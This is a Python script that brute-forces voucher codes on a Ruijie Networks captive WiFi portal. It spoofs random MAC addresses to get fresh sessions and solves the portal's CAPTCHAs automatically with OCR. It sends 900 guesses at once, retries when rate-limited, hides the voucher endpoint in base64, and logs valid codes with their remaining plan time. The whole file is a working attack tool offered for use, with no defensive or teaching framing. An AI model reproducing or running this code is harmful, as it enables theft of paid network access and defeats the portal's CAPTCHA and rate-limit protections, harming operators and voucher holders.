import asyncio
import aiohttp
import json
import base64
import random
import re
import os
import string
import time
import cv2
import ddddocr
import numpy as np
from datetime import datetime, timedelta, timezone

# --- CONFIGURATION ---
CONCURRENCY = 900
BATCH_SIZE = 1000
OUTPUT_FILE = "success_codes.txt"
# ---------------------

# ANSI Color Codes
G = "\033[92m"      # Green
Y = "\033[93m"      # Yellow
M = "\033[95m"      # Magenta
C = "\033[96m"      # Cyan
CY = "\033[96m"     # Cyan
W = "\033[97m"      # White
B = "\033[94m"      # Blue
BOLD = "\033[1m"
LINE_CLEAR = "\033[2K"

# Counter နှင့် List များ (UI အတွက် သတ်မှတ်ရန်)
_checked_count = 1000
_current_code = ""
_scan_start = time.monotonic()
_total_count = None

_hits_count = 0       # အောင်မြင်တဲ့ အရေအတွက် (+1 ပေါင်းရန်)
_limits_count = 0     # Limited ဖြစ်သွားတဲ့ အရေအတွက် (+1 ပေါင်းရန်)
_success_list = []
_connector = None
_voucher_sem = asyncio.Semaphore(CONCURRENCY)
_ocr = ddddocr.DdddOcr(show_ad=False)

stop_scan = False     # Variable တက်မလာခြင်းမှ ကာကွယ်ရန်

# --- SAFE AREA PARSING FUNCTIONS ---
def _parse_minutes(val):
    try:
        mins = int(float(val))
        if mins >= 1440:
            return f"{mins // 1440} Days"
        elif mins >= 60:
            return f"{mins // 60} Hours"
        return f"{mins} Mins"
    except:
        return f"{val} min"

def _parse_seconds(val):
    try:
        secs = int(float(val))
        return _parse_minutes(secs // 60)
    except:
        return f"{val} sec"

def plan_to_minutes(plan_str):
    try:
        if "Day" in plan_str:
            return int(plan_str.split()[0]) * 1440
        elif "Hour" in plan_str:
            return int(plan_str.split()[0]) * 60
        elif "Min" in plan_str:
            return int(plan_str.split()[0])
        return 0
    except:
        return 0

# --- GENERATORS ---
def digit_generator(length):
    return "".join(random.choice(string.digits) for _ in range(length))

strings = string.ascii_lowercase + string.digits
def all_generator(length=6):
    return "".join(random.choice(strings) for _ in range(length))

strings_2 = string.ascii_lowercase
def ascii_generator(length=6):
    return "".join(random.choice(strings_2) for _ in range(length))

def iter_codes(mode):
    if mode in ["6", "7"]:
        length = int(mode)
        codes = [str(i).zfill(length) for i in range(10 ** length)]
        random.shuffle(codes)
        yield from codes
        return
    if mode == "8":
        while True:
            yield digit_generator(8)
    if mode == "ascii-lower":
        while True:
            yield ascii_generator(6)
    if mode == "all":
        while True:
            yield all_generator(6)
    raise ValueError(f"Unsupported scan mode: {mode}")

def write_success_code(code, status_type="SUCCESS"):
    with open(OUTPUT_FILE, "a", encoding="utf-8") as f:
        f.write(f"[{status_type}] {code}\n")

def get_mac():
    first_byte = random.choice([0x02, 0x06, 0x0A, 0x0E])
    mac = [first_byte] + [random.randint(0x00, 0xff) for _ in range(5)]
    return ':'.join(f'{x:02x}' for x in mac)

def replace_mac(url, new_mac):
    url = re.sub(r'(?<=mac=)[^&]+', new_mac, url)
    return url

async def get_session_id(session, session_url, previous_session_id=None):
    mac = get_mac()
    session_url = replace_mac(session_url, new_mac=mac)
    headers = {
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        'accept-language': 'en-US,en;q=0.9',
        'priority': 'u=0, i',
        'referer': session_url,
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36',
    }
    try:
        async with session.get(session_url, headers=headers, allow_redirects=True) as req:
            response = str(req.url)
            session_id = re.search(r"[?&]sessionId=([a-zA-Z0-9]+)", response)
            if session_id:
                return session_id.group(1)
            return previous_session_id
    except:
        return previous_session_id

def _ocr_sync(image_bytes):
    nparr = np.frombuffer(image_bytes, np.uint8)
    img = cv2.imdecode(nparr, cv2.IMREAD_COLOR)
    if img is None:
        return None
    gray = cv2.cvtColor(img, cv2.COLOR_BGR2GRAY)
    blur = cv2.GaussianBlur(gray, (3, 3), 0)
    _, thresh = cv2.threshold(blur, 0, 255, cv2.THRESH_BINARY + cv2.THRESH_OTSU)
    _, buffer = cv2.imencode('.png', thresh)
    result = _ocr.classification(buffer.tobytes())
    return result.upper()

async def Captcha_Text(image_bytes):
    return await asyncio.to_thread(_ocr_sync, image_bytes)

async def Captcha_Image(session, session_id):
    headers = {
        'authority': 'portal-as.ruijienetworks.com',
        'accept': 'image/avif,image/webp,image/apng,image/svg+xml,image/*,*/*;q=0.8',
        'referer': f'https://portal-as.ruijienetworks.com/download/static/maccauth/src/index.html?sessionId={session_id}',
        'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36',
    }
    params = {
        'sessionId': session_id,
        '_t': str(time.time()),
    }
    async with session.get('https://portal-as.ruijienetworks.com/api/auth/captcha/image', params=params, headers=headers) as req:
        return await req.read()

async def Varify_Captcha(session, session_id, text):
    headers = {
        'authority': 'portal-as.ruijienetworks.com',
        'accept': '*/*',
        'content-type': 'application/json',
        'origin': 'https://portal-as.ruijienetworks.com',
        'referer': f'https://portal-as.ruijienetworks.com/download/static/maccauth/src/index.html?sessionId={session_id}',
        'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36',
    }
    json_data = {
        'sessionId': session_id,
        'authCode': text,
    }
    try:
        async with session.post('https://portal-as.ruijienetworks.com/api/auth/captcha/verify', headers=headers, json=json_data) as req:
            data = await req.json()
            if data.get("success") == True:
                return session_id
            return None
    except:
        return None

# --- UI REFRESH (ငြိမ်သက်ပြီး တုန်ခါမှုမရှိသော ပြင်ဆင်မှု) ---
async def refresh_line_ui():
    global _checked_count, _current_code, _scan_start, _hits_count, _limits_count, _success_list
    
    elapsed = time.monotonic() - _scan_start
    speed = (_checked_count / elapsed) if elapsed > 0 else 0
    
    # မျက်နှာပြင် မရွေ့ဘဲ နေရာကွက်တိဖြစ်စေရန် အဟောင်းကို အရင်ရှင်းထုတ်ခြင်း
    os.system('cls' if os.name == 'nt' else 'clear')
    
    print(f"{M}======================================================{C}")
    print(f"{BOLD}{C}⚡ SPEED: {speed:.1f} c/s | Telegram : @SayarChit{C}")
    print(f"{BOLD}{C}🚦 TRIED: {_checked_count:,}{C}")
    print(f"{BOLD}{Y}🎯 CURRENT CODE: {_current_code}{C}")
    print(f"{BOLD}{W}🔴 [PRESS ENTER TO RETURN TO MAIN MENU]{C}")
    print(f"{M}======================================================{C}")
    print(f"{BOLD}{G}🟢 HITS    : {_hits_count}{C}")
    print(f"{BOLD}{B}🔵 LIMITS  : {_limits_count}{C}")
    print(f"{M}------------------------------------------------------{C}")
    
    if _success_list:
        valid_codes_str = ", ".join([item['code'] for item in _success_list])
        print(f"{BOLD}{G}Valid Active Now: {valid_codes_str}{C}")
        print(f"{M}------------------------------------------------------{C}")
        
        for item in _success_list:
            print(f"{BOLD}{G}[+] HIT: {item['code']:<8} | 🎫 {item['plan']:<25}{C}")
    else:
        print(f"{BOLD}{W}Waiting for Hits...{C}")
        
    print("", end="", flush=True)

# --- GET BALANCE (VOUCHER PLAN CHECK) ---
async def get_balance(session, session_id):
    url = f"https://portal-as.ruijienetworks.com/api/auth/balance/getBalance/{session_id}"
    headers = {
        'authority': 'portal-as.ruijienetworks.com',
        'accept': 'application/json, text/javascript, */*; q=0.01',
        'accept-language': 'en-US,en;q=0.9',
        'content-type': 'application/json',
        'referer': f'https://portal-as.ruijienetworks.com/download/static/maccauth/src/index.html?sessionId={session_id}',
        'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36',
        'x-requested-with': 'XMLHttpRequest'
    }
    try:
        async with session.get(url, headers=headers, timeout=aiohttp.ClientTimeout(total=8)) as resp:
            if resp.status != 200:
                return "Active"
            
            raw = await resp.text()
            
            # Regex ဖြင့် တန်ဖိုးများကို မူရင်းတိုင်း ဆွဲထုတ်ခြင်း
            target_keys = ['totalMinutes', 'remainingMinutes', 'remainMinutes', 'leftMinutes', 'balance', 'remaining']
            for key in target_keys:
                pattern = rf'"{key}"\s*:\s*([^,}}\]]+)'
                match = re.search(pattern, raw)
                if match:
                    val_str = match.group(1).strip().strip('"\'')
                    if val_str.lower() != 'null' and val_str != '':
                        try: return _parse_minutes(val_str)
                        except: return f"{val_str} min"

            second_keys = ['remainingSeconds', 'remainTime', 'remainingTime', 'leftTime', 'timeLeft', 'remain_time']
            for key in second_keys:
                pattern = rf'"{key}"\s*:\s*([^,}}\]]+)'
                match = re.search(pattern, raw)
                if match:
                    val_str = match.group(1).strip().strip('"\'')
                    if val_str.lower() != 'null' and val_str != '':
                        try: return _parse_seconds(val_str)
                        except: return f"{val_str} sec"

            return "Active"
    except:
        return "Active"

# --- PERFORM CHECK ---
async def perform_check(session_url, code, plan_filters=None):
    global _connector, stop_scan, _current_code
    if stop_scan:
        return None

    post_url = base64.b64decode(
        b'aHR0cHM6Ly9wb3J0YWwtYXMucnVpamllbmV0d29ya3MuY29tL2FwaS9hdXRoL3ZvdWNoZXIvP2xhbmc9ZW5fVVM='
    ).decode()

    _current_code = code
    await refresh_line_ui()

    response = None
    session_id = None
    plan_str = "Active"

    for attempt in range(3):
        if stop_scan:
            return None
        timeout = aiohttp.ClientTimeout(total=30)
        async with aiohttp.ClientSession(
            connector=_connector,
            connector_owner=False,
            cookie_jar=aiohttp.CookieJar(),
            timeout=timeout
        ) as task_session:
            session_id = await get_session_id(task_session, session_url)
            if not session_id:
                continue
            auth_code = None
            for _ in range(8):
                try:
                    image = await Captcha_Image(task_session, session_id)
                    text = await Captcha_Text(image)
                    if not text:
                        continue
                    if await Varify_Captcha(task_session, session_id, text):
                        auth_code = text
                        break
                except:
                    continue
            if not auth_code:
                continue
            data = {
                "accessCode": code,
                "sessionId": session_id,
                "apiVersion": 1,
                "authCode": auth_code,
            }
            headers = {
                "authority": "portal-as.ruijienetworks.com",
                "accept": "*/*",
                "accept-language": "en-US,en;q=0.9",
                "content-type": "application/json",
                "origin": "https://portal-as.ruijienetworks.com",
                "referer": f"https://portal-as.ruijienetworks.com/download/static/maccauth/src/index.html?RES=./../expand/res/mrlev58jlgslg49ervu&IS_EG=0&sessionId={session_id}",
                "user-agent": "Mozilla/5.0 (Linux; Android 12; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
            }
            try:
                async with task_session.post(post_url, json=data, headers=headers) as req:
                    response = await req.text()
                    
                    if response and 'logonUrl' in response:
                        try:
                            # ဤနေရာတွင် Cookie သက်ရောက်နေဆဲဖြစ်၍ တစ်ခါတည်း Plan လှမ်းစစ်ခြင်း
                            fetched = await get_balance(task_session, session_id)
                            if fetched:
                                plan_str = fetched
                        except:
                            pass
            except:
                return None
                
        if response and 'request limited' in response:
            continue
        break

    if not response:
        return None

    if 'logonUrl' in response:
        if plan_filters:
            try:
                code_mins = plan_to_minutes(plan_str)
                if not any(code_mins >= plan_to_minutes(f) for f in plan_filters):
                    return None
            except:
                pass
        
        return {"status": "SUCCESS", "code": code, "plan": plan_str}
    elif 'STA' in response:
        return {"status": "LIMITED", "code": code}
        
    return None

# --- RUN BRUTEFORCE ---
async def run_bruteforce(mode, session_url):
    global _total_count, _scan_start, _checked_count
    try:
        code_iter = iter_codes(mode)
    except ValueError as e:
        print(f"{BOLD}{M}❌ Error: {e}{C}")
        return

    _total_count = 10 ** int(mode) if mode in ["6", "7"] else None
    _scan_start = time.monotonic()
    
    print("\033[2J\033[H", end="")

    while True:
        batch = []
        for _ in range(BATCH_SIZE):
            try:
                batch.append(next(code_iter))
            except StopIteration:
                break
            
        if not batch:
            break
    
        async def _check(code):
            global _hits_count, _limits_count, _success_list, _checked_count
            async with _voucher_sem:
                _checked_count += 1 # တကယ့် Real-time speed အတွက် loop ပတ်တိုင်း တိုးပေးခြင်း
                res = await perform_check(session_url, code)
                
                if res and isinstance(res, dict):
                    status_type = res.get("status")
                    auth_code = res.get("code")
                    
                    if status_type == "SUCCESS":
                        _hits_count += 1
                        plan_info = res.get("plan", "Active")
                        
                        _success_list.append({
                            "code": auth_code,
                            "plan": plan_info
                        })
                        write_success_code(auth_code, "SUCCESS")
                        
                    elif status_type == "LIMITED":
                        _limits_count += 1
                        write_success_code(auth_code, "LIMITED")
                    
                    await refresh_line_ui()
                else:
                    await refresh_line_ui()
    
        await asyncio.gather(*[_check(code) for code in batch], return_exceptions=True)

# --- MAIN SYSTEM ---
async def main():
    global _connector, _scan_start
    _connector = aiohttp.TCPConnector(
        limit=2000,
        ttl_dns_cache=300,
        ssl=False
    )
    
    os.system('cls' if os.name == 'nt' else 'clear')
    print(f"{BOLD}{CY}┌─────────────────────────────────┐{C}")
    print(f"{BOLD}{CY}│       BY SayarChit                │{C}")
    print(f"{BOLD}{CY}└─────────────────────────────────┘{C}")
    
    session_url = input(f"{BOLD}{W}🔗 Enter Session URL: {C}").strip()
    if not session_url:
        print(f"{BOLD}{M}❌ Invalid Session URL!{C}")
        await _connector.close()
        return
        
    mode = input(f"{BOLD}{W}🔢 Enter Scan Mode (6, 7, 8, ascii-lower, all): {C}").strip()
    print(f"\n{BOLD}{Y}[!] Listening for target endpoints. Premium Dynamic UI running...{C}")
    
    _scan_start = time.monotonic()
    print("\033[2J\033[H", end="")
    
    try:
        await run_bruteforce(mode, session_url)
    finally:
        await _connector.close()

if __name__ == '__main__':
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print(f"\n\n{BOLD}{M}🛑 Operation stopped by user.{C}\n")
